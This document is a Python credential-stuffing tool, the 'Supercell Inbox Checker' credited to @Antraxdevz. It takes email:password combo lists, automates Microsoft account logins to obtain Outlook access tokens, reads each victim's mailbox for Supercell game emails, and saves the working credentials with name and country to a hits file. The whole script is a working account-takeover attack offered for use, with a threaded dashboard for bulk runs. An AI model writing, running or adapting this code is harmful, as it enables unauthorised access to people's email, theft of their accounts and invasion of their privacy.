import sys
from datetime import datetime
import requests
import json
import uuid
import re
import time
import os
import threading
from urllib.parse import quote
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock
from rich import print as rprint
from rich.console import Console
from rich.live import Live
from rich.panel import Panel
from rich.progress import BarColumn, MofNCompleteColumn, Progress, SpinnerColumn, TextColumn, TimeElapsedColumn, TimeRemainingColumn
from rich.table import Table
from rich.text import Text
from rich.box import Box, DOUBLE, HEAVY, ROUNDED
from rich.columns import Columns
from rich import box
from rich.prompt import Confirm
from rich.align import Align
from rich.layout import Layout
from rich.rule import Rule
from rich.style import Style
import colorama
from colorama import Fore as _F, Style as _S
import shutil

try:
    import pyfiglet as _pyfiglet
    _HAS_FIG = True
except ImportError:
    _HAS_FIG = False

colorama.init(autoreset=True)
console = Console()
_shutil_ui = shutil

_CY = _F.CYAN + _S.BRIGHT
_GN = _F.GREEN + _S.BRIGHT
_RD = _F.RED + _S.BRIGHT
_YL = _F.YELLOW + _S.BRIGHT
_MG = _F.MAGENTA + _S.BRIGHT
_WH = _F.WHITE + _S.BRIGHT
_BLU = _F.BLUE + _S.BRIGHT
_DIM = _S.DIM
_RST = _S.RESET_ALL
_BRT = _S.BRIGHT
_ITL = "\033[3m"
_SL = "\033[38;5;240m"
_GR = "\033[38;5;114m"
_GD = "\033[38;5;222m"

P = 'bold bright_cyan'
S = 'bold bright_magenta'
OK = 'bold bright_green'
ER = 'bold bright_red'
WN = 'bold yellow'
MU = 'dim'
TX = 'bright_white'
BL = 'cyan'

def _tw():
    return _shutil_ui.get_terminal_size((80, 24)).columns

def _w(n=72):
    return min(_tw() - 4, n)

def _ts():
    return datetime.now().strftime('%H:%M:%S')

def _visible_len(text):
    import re
    return len(re.sub(r'\x1b\[[0-9;]*m', '', str(text)))

def _strip_rich(text):
    return re.sub('\\[/?[^\\]]+\\]', '', str(text))

def _log(level: str, msg: str, indent: str='  '):
    col, icon = _LOG_ICONS.get(level, (_DIM, '·'))
    clean = _strip_rich(msg)
    print(f'{indent}{col}{icon}{_RST}  {clean}')

_LOG_ICONS = {
    'INFO': (_CY, 'ℹ'),
    'SUCCESS': (_GN, '✔'),
    'WARNING': (_YL, '⚠'),
    'ERROR': (_RD, '✖'),
    'DEBUG': (_DIM, '·'),
    'REQUEST': (_CY, '→'),
    'RESPONSE': (_CY, '←'),
    'RETRY': (_YL, '↺'),
    'THREAD': (_MG, '⧫'),
    'SAVE': (_GN, '⬇'),
    'HIT': (_GN, '🎯'),
    'BAN': (_RD, '🚫')
}

class Colors:

    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    END = '\033[0m'

class SupercellChecker:
    def __init__(self):
        self.session = requests.Session()
        self.uuid = str(uuid.uuid4())
        self.supercell_patterns = [
            "noreply@supercell.com",
            "no-reply@clashofclans.com",
            "noreply@clashroyale.com",
            "noreply@brawlstars.com",
            "noreply@hayday.com",
            "noreply@boombeach.com",
            "@supercell.com"
        ]

    def parse_country_from_json(self, json_data):

        if not json_data or not isinstance(json_data, dict):
            return ''
        
        try:
            if "location" in json_data and isinstance(json_data["location"], dict):
                location = json_data["location"]
                for key in ["country", "countryCode", "region", "name"]:
                    if key in location and location[key]:
                        return str(location[key])
            
            if "user" in json_data and isinstance(json_data["user"], dict):
                user = json_data["user"]
                for key in ["country", "location", "region"]:
                    if key in user and user[key]:
                        return str(user[key])
            
            if "profile" in json_data and isinstance(json_data["profile"], dict):
                profile = json_data["profile"]
                for key in ["country", "location", "address"]:
                    if key in profile and profile[key]:
                        return str(profile[key])
            
            for key, value in json_data.items():
                if isinstance(value, str) and len(value) == 2 and value.isalpha() and value.upper() == value:
                    return value
                if isinstance(value, dict):
                    result = self.parse_country_from_json(value)
                    if result:
                        return result
        
        except Exception:
            pass
        return ''

    def parse_name_from_json(self, json_data):

        if not json_data or not isinstance(json_data, dict):
            return ''
        
        try:
            if "name" in json_data and json_data["name"]:
                return str(json_data["name"])
            
            if "displayName" in json_data and json_data["displayName"]:
                return str(json_data["displayName"])
            
            if "user" in json_data and isinstance(json_data["user"], dict):
                for key in ["name", "displayName", "username"]:
                    if key in json_data["user"] and json_data["user"][key]:
                        return str(json_data["user"][key])
            
            if "profile" in json_data and isinstance(json_data["profile"], dict):
                for key in ["name", "displayName", "givenName"]:
                    if key in json_data["profile"] and json_data["profile"][key]:
                        return str(json_data["profile"][key])
            
            for value in json_data.values():
                if isinstance(value, dict):
                    result = self.parse_name_from_json(value)
                    if result:
                        return result
        
        except Exception:
            pass
        return ''

    def count_supercell_emails(self, text):

        if not text:
            return 0
        
        text_lower = text.lower()
        patterns = [
            r'noreply@supercell\.com',
            r'no-reply@clashofclans\.com', 
            r'noreply@clashroyale\.com',
            r'noreply@brawlstars\.com',
            r'noreply@hayday\.com',
            r'@supercell\.com'
        ]
        
        count = 0
        for pattern in patterns:
            count += len(re.findall(pattern, text_lower))
        return count

    def check(self, email, password):

        url1 = f'https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress={email}'
        
        headers1 = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "en-US,en;q=0.9",
            "Referer": "https://login.live.com/",
            "Origin": "https://login.live.com"
        }
        
        try:
            r1 = self.session.get(url1, headers=headers1, timeout=15)
            
            if "Domain does not exist" in r1.text or "no such domain" in r1.text or "Not Found" in r1.text or "Invalid" in r1.text:
                return {"status": "bad", "error": "No Microsoft account", "retry": False, "code": 0}
            
            if "login.microsoftonline.com" not in r1.text and "login.live.com" not in r1.text:
                return {"status": "bad", "error": "Invalid response", "retry": False, "code": 0}
            
            r2 = self.session.get(f'https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?client_info=1&haschrome=1&login_hint={email}&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D', 
                                 headers=headers1, allow_redirects=True, timeout=15)
            
            url_match = re.search(r'urlPost:"([^"]+)"', r2.text)
            ppft_match = re.search(r'value="([^"]+)" name="PPFT"', r2.text)
            
            if not url_match or not ppft_match:
                return {"status": "bad", "error": "Could not extract login parameters", "retry": True, "code": 0}
            
            post_url = url_match.group(1).replace('\\/', '/')
            ppft = ppft_match.group(1)
            
            login_data = f'i13=1&login={email}&loginfmt={email}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd={password}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT={ppft}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960'
            
            headers3 = {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Content-Type": "application/x-www-form-urlencoded",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Referer": r2.url
            }
            
            r3 = self.session.post(post_url, data=login_data, headers=headers3, allow_redirects=False, timeout=15)
            
            if "If you are not redirected" in r3.text or r3.text.count("login") > 5 or "success" in r3.text.lower():
                return {"status": "hit", "result": "login_success", "retry": False, "code": 1}
            
            if "incorrect" in r3.text.lower() or "Invalid" in r3.text or "auth" in r3.text and "fail" in r3.text:
                return {"status": "bad", "error": "Invalid credentials", "retry": False, "code": 0}
            
            if "verify" in r3.text.lower() and "email" in r3.text.lower():
                return {"status": "verification_required", "error": "Email verification required", "retry": False, "code": 0}
            
            location = r3.headers.get('Location', '')
            if not location:
                return {"status": "bad", "error": "No redirect location", "retry": True, "code": 0}
            
            code_match = re.search(r'code=([^&]+)', location)
            if not code_match:
                return {"status": "bad", "error": "No authorization code", "retry": True, "code": 0}
            
            code = code_match.group(1)
            
            mspcid = self.session.cookies.get('MSPCID', '')
            if not mspcid:
                return {"status": "bad", "error": "No MSPCID cookie", "retry": True, "code": 0}
            
            cid = mspcid.upper()
            
            token_url = "https://login.live.com/oauth20_token.srf"
            token_data = f'client_info=1&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D&grant_type=authorization_code&code={code}&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access'
            
            headers4 = {
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": "Mozilla/5.0"
            }
            
            r4 = self.session.post(token_url, data=token_data, headers=headers4, timeout=15)
            
            if "error" in r4.text:
                return {"status": "bad", "error": "Token exchange failed", "retry": False, "code": 0}
            
            token_json = r4.json()
            access_token = token_json.get('access_token', '')
            
            if not access_token:
                return {"status": "bad", "error": "No access token", "retry": False, "code": 0}
            
            profile_headers = {
                "Authorization": f'Bearer {access_token}',
                "User-Agent": "Mozilla/5.0",
                "Accept": "application/json"
            }
            
            country = ''
            name = ''
            
            try:
                r5 = self.session.get("https://graph.microsoft.com/v1.0/me", headers=profile_headers, timeout=15)
                if r5.status_code == 200:
                    profile = r5.json()
                    country = self.parse_country_from_json(profile)
                    name = self.parse_name_from_json(profile)
            except Exception:
                pass
            
            if not country:
                try:
                    r5b = self.session.get("https://graph.microsoft.com/v1.0/me?$select=country,displayName", headers=profile_headers, timeout=15)
                    if r5b.status_code == 200:
                        graph_data = r5b.json()
                        if not country:
                            country = self.parse_country_from_json(graph_data)
                        if not name:
                            name = self.parse_name_from_json(graph_data)
                except Exception:
                    pass
            
            result = {
                "access_token": access_token,
                "cid": cid,
                "request_id": str(uuid.uuid4()),
                "preferred_username": email,
                "name": name if name else email.split('@')[0],
                "country": country if country else "Unknown"
            }
            
            messages_headers = {
                "Authorization": f'Bearer {access_token}',
                "User-Agent": "Mozilla/5.0",
                "Accept": "application/json"
            }
            
            found_count = 0
            all_text = ''
            
            try:
                r6 = self.session.post(f'https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0', data='', headers=result, timeout=30)
                if r6.status_code == 200:
                    all_text += r6.text
            except Exception:
                pass
            
            try:
                r7 = self.session.get('https://outlook.office365.com/api/v2.0/me/messages?$top=50&$select=From,Subject,Body', headers=messages_headers, timeout=30)
                if r7.status_code == 200:
                    messages_data = r7.json()
                    if "value" in messages_data:
                        for message in messages_data["value"]:
                            sender = message.get("From", {})
                            if isinstance(sender, dict):
                                email_address = sender.get("EmailAddress", {})
                                if isinstance(email_address, dict):
                                    sender_email = email_address.get("Address", "").lower()
                                    if "supercell" in sender_email or "clashofclans" in sender_email or "clashroyale" in sender_email:
                                        found_count += 1
                            subject = message.get("Subject", "").lower()
                            body = message.get("Body", {}).get("Content", "").lower()
                            if "supercell" in subject or "supercell" in body:
                                found_count += 1
            except Exception:
                pass
            
            if all_text:
                found_count += self.count_supercell_emails(all_text)
            
            result["supercell_count"] = found_count
            
            if found_count > 0:
                return {"status": "hit", "result": result, "retry": False, "code": 2}
            else:
                return {"status": "hit", "result": result, "retry": False, "code": 1}
            
        except Exception:
            return {"status": "bad", "error": "Connection error", "retry": True, "code": 0}

class ResultManager:
    def __init__(self):
        self.supercell_file = "supercell_hits_by_@Antraxdevz.txt"

    def save_supercell_hit(self, email, password, result_data):

        country = result_data.get("country", "").strip().upper()
        name = result_data.get("name", "")
        found_count = result_data.get("supercell_count", 0)
        
        result_line = f'{email}:{password}'
        if country:
            result_line += f' | Country: {country}'
        if name:
            result_line += f' | Name: {name}'
        result_line += ' | Keyword: noreply@supercell.com'
        result_line += f' | Found: {found_count}'
        result_line += ' | by = @Antraxdevz\n'
        
        with open(self.supercell_file, 'a', encoding='utf-8') as f:
            f.write(result_line)

class LiveStats:
    def __init__(self, total):
        self.total = total
        self.checked = 0
        self.hits = 0
        self.bads = 0
        self.retries = 0
        self.unknown = 0
        self.start_time = time.time()
        self.lock = Lock()
        self.last_results = []
        self.hit_accounts = []

    def update(self, status, email=None, password=None, result_data=None):
        with self.lock:
            self.checked += 1
            if status == "hit" and result_data:
                self.hits += 1
                if email and password:
                    self.hit_accounts.append((email, password, result_data))
            elif status == "bad":
                self.bads += 1
            elif status == "retry":
                self.retries += 1
            else:
                self.unknown += 1
            
            self.last_results.append((status, email))
            if len(self.last_results) > 20:
                self.last_results.pop(0)

    def get_stats(self):
        with self.lock:
            elapsed = max(0, time.time() - self.start_time)
            cpm = int(self.checked / elapsed * 60) if elapsed > 0 else 0
            return {
                "total": self.total,
                "checked": self.checked,
                "hits": self.hits,
                "bads": self.bads,
                "retries": self.retries,
                "unknown": self.unknown,
                "cpm": cpm,
                "elapsed": elapsed
            }

    def get_recent(self):
        with self.lock:
            return list(self.last_results)

class BulkLiveDashboard:
    def __init__(self, total_accounts: int, max_threads: int = 5):
        self.total = total_accounts
        self.done = 0
        self.hits = 0
        self.bads = 0
        self.retries = 0
        self.unknown = 0
        self.start_time = time.time()
        self.active_threads = max_threads
        self.max_threads = max_threads
        self.recent = []
        self.hit_list = []
        self._lock = Lock()
        self._spinner_frames = '⣾⣽⣻⢿⡿⣟⣯⣷'
        self._tick = 0
        self._dirty = True
        self._live = None
        self._stop_event = threading.Event()
        self._render_thread = None

    def record(self, status: str, email: str = None, password: str = None, result_data: dict = None):
        with self._lock:
            self.done += 1
            n = self.done
            
            if status == "hit":
                self.hits += 1
                if email and password:
                    self.hit_list.append((email, password, result_data))
                tag = '[bold bright_green]🎯 HIT[/bold bright_green]'
                detail = ''
                if result_data:
                    country = result_data.get('country', '')
                    count = result_data.get('supercell_count', 0)
                    if country:
                        detail = f' [dim]{country}[/dim]'
                    if count:
                        detail += f' [dim]({count} emails)[/dim]'
                line = f'[dim]{n:>4}[/dim]  [green]✓[/green]  [cyan]{email}[/cyan]  {tag}{detail}'
            elif status == "bad":
                self.bads += 1
                line = f'[dim]{n:>4}[/dim]  [red]✗[/red]  [dim]{email}[/dim]  [red]Invalid[/red]'
            elif status == "retry":
                self.retries += 1
                line = f'[dim]{n:>4}[/dim]  [yellow]↺[/yellow]  [dim]{email}[/dim]  [yellow]Retry[/yellow]'
            else:
                self.unknown += 1
                line = f'[dim]{n:>4}[/dim]  [magenta]?[/magenta]  [dim]{email}[/dim]  [magenta]Unknown[/magenta]'
            
            self.recent.append(line)
            if len(self.recent) > 25:
                self.recent.pop(0)
            self._dirty = True

    def set_active_threads(self, n: int):
        with self._lock:
            self.active_threads = n
            self._dirty = True

    def _render(self) -> Panel:
        with self._lock:
            done, total = self.done, self.total
            hits, bads, retries, unknown = self.hits, self.bads, self.retries, self.unknown
            active, max_thr = self.active_threads, self.max_threads
            recent = list(self.recent)
            hit_list = list(self.hit_list)
            elapsed = time.time() - self.start_time
            self._tick = (self._tick + 1) % len(self._spinner_frames)
            spinner = self._spinner_frames[self._tick]
            
        pct = done / total * 100 if total else 0
        rate = done / elapsed if elapsed > 0 else 0
        e_str = f'{int(elapsed//3600)}:{int(elapsed%3600//60):02d}:{int(elapsed%60):02d}'
        bw = 48
        filled = int(pct / 100 * bw)
        bar = f'[bright_cyan]{"█"*filled}[/bright_cyan][dim]{"░"*(bw-filled)}[/dim]'
        tc = 'bright_green' if active == max_thr else 'bright_red'
        
        outer = Table(show_header=False, box=None, padding=(0, 0), expand=True, show_edge=False)
        outer.add_column(no_wrap=True)
        
        hdr = Table(show_header=False, box=None, padding=(0, 2), expand=True, show_edge=False)
        hdr.add_column(ratio=1)
        hdr.add_column(ratio=1)
        hdr.add_column(ratio=1)
        hdr.add_row(
            Text.from_markup(f'[dim]elapsed[/dim] [white]{e_str}[/white]'),
            Text.from_markup(f'[{tc}]⚙ {active}/{max_thr} threads[/{tc}]', justify='center'),
            Text.from_markup(f'[dim]{done:,}/{total:,}[/dim]', justify='right')
        )
        outer.add_row(Panel(hdr, border_style='grey30', box=ROUNDED, padding=(0, 1), expand=True))
        
        prog = Table(show_header=False, box=None, padding=(0, 1), expand=True, show_edge=False)
        prog.add_column(no_wrap=True)
        prog.add_row(Text.from_markup(f'[bright_cyan]{spinner}[/bright_cyan]  {bar}  [bold bright_yellow]{pct:.1f}%[/bold bright_yellow]  [dim]{rate:.1f}/s[/dim]'))
        outer.add_row(Panel(prog, border_style='bright_cyan', box=ROUNDED, padding=(0, 1), expand=True))
        
        left = Table(show_header=False, box=None, padding=(0, 1), expand=True, show_edge=False)
        left.add_column(width=14, no_wrap=True)
        left.add_column(no_wrap=True)
        for label, val, color in [
            ('TOTAL', done, 'bold white'),
            ('🎯 HITS', hits, 'bold bright_green'),
            ('✗ BAD', bads, 'bold bright_red'),
            ('↺ RETRIES', retries, 'bold yellow'),
            ('? UNKNOWN', unknown, 'bold bright_magenta')
        ]:
            left.add_row(Text.from_markup(f'[dim]{label}[/dim]'), Text.from_markup(f'[{color}]{val:,}[/{color}]'))
            
        right = Table(show_header=False, box=None, padding=(0, 1), expand=True, show_edge=False)
        right.add_column(width=16, no_wrap=True)
        right.add_column(no_wrap=True)
        
        eta = (total - done) / rate if rate > 0 else 0
        right.add_row(Text.from_markup('[dim]CPM[/dim]'), Text.from_markup(f'[bold bright_cyan]{rate * 60:.0f}[/bold bright_cyan]'))
        right.add_row(Text.from_markup('[dim]ETA[/dim]'), Text.from_markup(f'[dim]{int(eta // 60)}m {int(eta % 60):02d}s[/dim]'))
        
        if hit_list:
            right.add_row(Text(''), Text(''))
            right.add_row(Text.from_markup('[dim]Recent Hits[/dim]'), Text(''))
            for email, _, data in hit_list[-3:]:
                country = data.get('country', '') if data else ''
                if country:
                    right.add_row(Text(''), Text.from_markup(f'[cyan]{email[:20]}[/cyan] [dim]{country}[/dim]'))
                else:
                    right.add_row(Text(''), Text.from_markup(f'[cyan]{email[:20]}[/cyan]'))
        
        two_col = Table(show_header=False, box=None, padding=(0, 0), expand=True, show_edge=False)
        two_col.add_column(ratio=1)
        two_col.add_column(ratio=1)
        two_col.add_row(
            Panel(left, title='[dim]STATS[/dim]', border_style='bright_blue', box=ROUNDED, padding=(0, 1), expand=True),
            Panel(right, title='[dim]DETAILS[/dim]', border_style='bright_blue', box=ROUNDED, padding=(0, 1), expand=True)
        )
        outer.add_row(two_col)
        
        log = Table(show_header=False, box=None, padding=(0, 1), expand=True, show_edge=False)
        log.add_column(no_wrap=True)
        for line in (list(recent)[-12:] if recent else ['[dim]Waiting for results...[/dim]']):
            log.add_row(Text.from_markup(line))
        outer.add_row(Panel(log, title='[dim]LIVE LOG[/dim]', border_style='bright_magenta', box=ROUNDED, padding=(0, 1), expand=True))
        
        return Panel(
            outer,
            title='[bold bright_magenta] SUPERCELL INBOX CHECKER  @Antraxdevz [/bold bright_magenta]',
            border_style='bright_cyan',
            box=HEAVY,
            padding=(0, 1)
        )

    def start(self):
        self._stop_event.clear()
        self._live = Live(console=Console(), refresh_per_second=30, screen=True)
        self._live.start()
        self._render_thread = threading.Thread(target=self._render_loop, daemon=True)
        self._render_thread.start()

    def _render_loop(self):
        while not self._stop_event.is_set():
            if self._dirty:
                self._live.update(self._render())
                with self._lock:
                    self._dirty = False
            time.sleep(0.016)

    def stop(self):
        self._stop_event.set()
        if self._render_thread:
            self._render_thread.join(timeout=0.5)
        if self._live:
            self._live.stop()

    def render(self) -> Panel:
        return self._render()

    def display_final_stats(self):
        with self._lock:
            done, total = self.done, self.total
            hits, bads, retries, unknown = self.hits, self.bads, self.retries, self.unknown
            elapsed = time.time() - self.start_time
            rate = done / elapsed if elapsed > 0 else 0

        results_table = Table(
            title="[bold bright_yellow]◈ SESSION COMPLETE[/bold bright_yellow]",
            title_style="bold bright_yellow",
            box=DOUBLE,
            border_style="bright_yellow",
            show_header=True,
            header_style="bold dim",
            padding=(0, 2),
            expand=False
        )
        results_table.add_column("Category", style="dim", no_wrap=True, width=16)
        results_table.add_column("Count", justify="right", style="bright_white", width=12)
        results_table.add_column("Pct", justify="right", style="bright_yellow", width=8)
        results_table.add_column("Bar", no_wrap=True)

        denom = max(total, 1)
        for label, count, color in [
            ("🎯  Hits", hits, "bright_green"),
            ("✖  Bad", bads, "bright_red"),
            ("↺  Retries", retries, "bright_yellow"),
            ("?  Unknown", unknown, "bright_magenta")
        ]:
            pct_str = f'{count / denom * 100:.1f}%' if denom else '0.0%'
            filled = int(count / denom * 20) if denom else 0
            bar = f"[{color}]{'█' * filled}[/{color}][dim]{'░' * (20 - filled)}[/dim]"
            results_table.add_row(f"[{color}]{label}[/{color}]", f"[{color}]{count:,}[/{color}]", pct_str, bar)

        console.print(Panel(results_table, border_style="bright_yellow", box=HEAVY, padding=(0, 1)))

        stats_table = Table(
            title="[bold bright_cyan]◈ SESSION STATS[/bold bright_cyan]",
            box=ROUNDED,
            border_style="bright_cyan",
            show_header=False,
            padding=(0, 2),
            expand=False
        )
        stats_table.add_column(style="dim", width=16, no_wrap=True)
        stats_table.add_column(style="bright_white", no_wrap=True)

        for label, val in [
            ("⏱  Time", f"{int(elapsed // 60)}m {int(elapsed % 60)}s"),
            ("⚡  Rate", f"{rate:.2f} acc/s"),
            ("◈  Processed", f"{done:,}/{total:,}"),
            ("🎯  Hit Rate", f"{hits / done * 100:.1f}%" if done else "0.0%")
        ]:
            stats_table.add_row(label, val)

        console.print(Panel(stats_table, border_style="bright_cyan", box=ROUNDED, padding=(0, 1)))

        footer_text = Text()
        footer_text.append("⬡  Powered by @Antraxdevz ", style="magenta bold")
        console.print(Panel(Align.center(footer_text), border_style="magenta", box=ROUNDED, padding=(0, 1)))
        console.print()

def display_banner():
    clear_screen()
    w = _w(74)
    
    banner_lines = [
        r"   ███████╗██╗   ██╗██████╗ ███████╗██████╗ ███████╗██╗     ██╗",
        r"   ██╔════╝██║   ██║██╔══██╗██╔════╝██╔══██╗██╔════╝██║     ██║",
        r"   ███████╗██║   ██║██████╔╝█████╗  ██████╔╝█████╗  ██║     ██║",
        r"   ╚════██║██║   ██║██╔═══╝ ██╔══╝  ██╔══██╗██╔══╝  ██║     ██║",
        r"   ███████║╚██████╔╝██║     ███████╗██║  ██║███████╗███████╗██║",
        r"   ╚══════╝ ╚═════╝ ╚═╝     ╚══════╝╚═╝  ╚═╝╚══════╝╚══════╝╚═╝",
    ]

    print(f"\n  {_MG}┏{'━' * w}┓{_RST}")

    for line in banner_lines:
        print(f"  {_MG}┃{_RST}{_MG}{line}{_RST}{' ' * (w - len(line))}{_MG}┃{_RST}")
        time.sleep(0.02)

    print(f"  {_MG}┣{'━' * w}┫{_RST}")

    tool = f"{_BRT}{_WH}Supercell Inbox Checker{_RST}"
    version = f"{_GD}v1{_RST}"
    author = f"{_DIM}By{_RST} {_MG}{_BRT}@Antraxdevz{_RST}"

    left = f"  {tool}  {version}"
    right = f"{author}  "

    import re
    def vlen(s): return len(re.sub(r"\033\[[0-9;]*m", "", s))

    total_visible = vlen(left) + vlen(right)
    gap = max(w - total_visible, 1)
    print(f"  {_MG}┃{_RST}{left}{' ' * gap}{right}{_MG}┃{_RST}")

    print(f"  {_MG}┗{'━' * w}┛{_RST}")
    print()

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def print_stats_display(stats):

    elapsed_str = time.strftime('%H:%M:%S', time.gmtime(stats["elapsed"]))
    display = f'''
{_CY}{_BRT}┌────────────────────────────────────────────────────────┐
│              SUPERCELL INBOX CHECKER                 │
├────────────────────────────────────────────────────────┤
│  {_WH}CHECKED: {_CY}{stats["checked"]:6d}/{stats["total"]:<6d}{_WH} CPM: {_CY}{stats["cpm"]:6.0f}{_CY}     │
│  {_GN}HIT: {_CY}{stats["hits"]:6d}   {_RD}BAD: {_CY}{stats["bads"]:6d}   {_YL}RETRIES: {_CY}{stats["retries"]:4d}   │
│  {_MG}UNKNOWN:{_CY}{stats["unknown"]:4d}   {_WH}TIME: {_CY}{elapsed_str:<12} │
└────────────────────────────────────────────────────────┘{_RST}
'''
    print(f'\x1b[2K\r{display}', end='', flush=True)

def main():
    clear_screen()
    display_banner()
    
    console.print(Panel(
        Text(" SUPERCELL CHECKER ", style="bold bright_red") + 
        Text("\n   - @Antraxdevz ", style="dim"),
        border_style="bright_red",
        box=box.ROUNDED,
        expand=False
    ))
    print()
    
    console.print(Panel(
        Text("⬡  SUPERCELL INBOX CHECKER", style="bold bright_white") +
        Text(" — scan Microsoft accounts for Supercell emails", style="dim") +
        Text("\n   Results → supercell_hits_by_@Antraxdevz.txt", style="dim"),
        border_style="bright_yellow",
        box=box.ROUNDED,
        expand=False
    ))
    print()
    
    try:

        file_path = input(f'  {_CY}⎆{_RST}  Combo file path {_DIM}(e.g., combos.txt){_RST}  {_CY}❯{_RST} ').strip()
        
        if not file_path:
            _log('ERROR', 'No file path provided.')
            input(f'\n  {_DIM}Press Enter to exit{_RST} ')
            return
        
        if not os.path.exists(file_path):
            _log('ERROR', f'File not found: {file_path}')
            input(f'\n  {_DIM}Press Enter to exit{_RST} ')
            return
        
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = [l.strip() for l in f.readlines() if l.strip() and ':' in l]
        
        if not lines:
            _log('ERROR', 'No valid accounts found in file.')
            input(f'\n  {_DIM}Press Enter to exit{_RST} ')
            return
        
        _log('SUCCESS', f'Loaded [bold]{len(lines):,}[/bold] accounts')
        
        console.print(Panel(
            Text("Select Thread Count", style="bold bright_white"),
            border_style="bright_cyan",
            box=box.ROUNDED,
            expand=False
        ))
        
        while True:
            try:
                raw_t = input(f'  {_CY}❯ Threads 1-25 {_DIM}(default 5){_RST}  {_CY}❯{_RST} ').strip()
                num_threads = int(raw_t) if raw_t else 5
                if 1 <= num_threads <= 25:
                    break
                _log('ERROR', 'Enter a value between 1 and 25.')
            except ValueError:
                _log('ERROR', 'Invalid input — enter a number.')
        
        _log('SUCCESS', f'Running with [bold]{num_threads}[/bold] thread(s)')
        print()
        
        result_manager = ResultManager()
        total_accounts = len(lines)
        
        console.print(Panel(
            Text(f"Output: {result_manager.supercell_file}", style="bright_cyan") +
            Text(f"\nAccounts: {total_accounts:,}", style="dim") +
            Text(f"\nThreads: {num_threads}", style="dim"),
            border_style="bright_cyan",
            box=box.ROUNDED,
            expand=False
        ))
        print()
        
        _log('INFO', 'Starting check...')
        time.sleep(0.5)
        clear_screen()
        display_banner()
        
        dashboard = BulkLiveDashboard(total_accounts, max_threads=num_threads)
        dashboard.start()
        
        account_index_counter = [0]
        index_lock = threading.Lock()
        
        def process_account(line_data):
            line, idx = line_data
            email, password = line.split(':', 1)
            email = email.strip()
            password = password.strip()
            
            checker = SupercellChecker()
            result = checker.check(email, password)
            
            status = result.get("status", "unknown")
            
            if status == "hit":
                result_data = result.get("result", {})
                dashboard.record(status, email, password, result_data)

                result_manager.save_supercell_hit(email, password, result_data)
            else:
                dashboard.record(status, email)
            
            with index_lock:
                account_index_counter[0] += 1
                if account_index_counter[0] % 5 == 0 or account_index_counter[0] == total_accounts:
                    pass  
        
        try:
            with ThreadPoolExecutor(max_workers=num_threads) as executor:
                line_data = [(line, i) for i, line in enumerate(lines, 1)]
                futures = {executor.submit(process_account, ld): ld for ld in line_data}
                for future in as_completed(futures):
                    try:
                        future.result(timeout=60)
                    except Exception as e:
                        _log('WARNING', f'Account processing error: {e}')
        except KeyboardInterrupt:
            _log('WARNING', 'Interrupted — stopping...')
        finally:
            dashboard.stop()
            sys.stdout.write('\x1b[H\x1b[J')
            sys.stdout.flush()
        
        print()
        dashboard.display_final_stats()
        
        try:
            stats = dashboard._lock

            with open('check_summary.txt', 'w', encoding='utf-8') as f:
                f.write(f'Supercell Inbox Checker Summary\n')
                f.write(f'================================\n')
                f.write(f'Time: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}\n')
                f.write(f'Total Accounts: {total_accounts}\n')
                f.write(f'Threads: {num_threads}\n')
                f.write(f'Results saved: {result_manager.supercell_file}\n')
                f.write(f'================================\n')
        except Exception:
            pass
        
        print(f'\n  {_DIM}Results saved to: {result_manager.supercell_file}{_RST}')
        print(f'  {_DIM}Summary saved to: check_summary.txt{_RST}')
        print()
        input(f'  {_DIM}Press Enter to exit{_RST} ')
        
    except KeyboardInterrupt:
        print(f'\n  {_YL}⚠  Terminated by user.{_RST}\n')
    except Exception as e:
        _log('ERROR', f'Unexpected error: {e}')
        input(f'\n  {_DIM}Press Enter to exit{_RST} ')

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f'\n  {_YL}⚠  Script terminated by user.{_RST}\n')
    except Exception as e:
        import traceback
        print(f'\n  {_RD}✖  Unexpected error: {e}{_RST}')
        traceback.print_exc()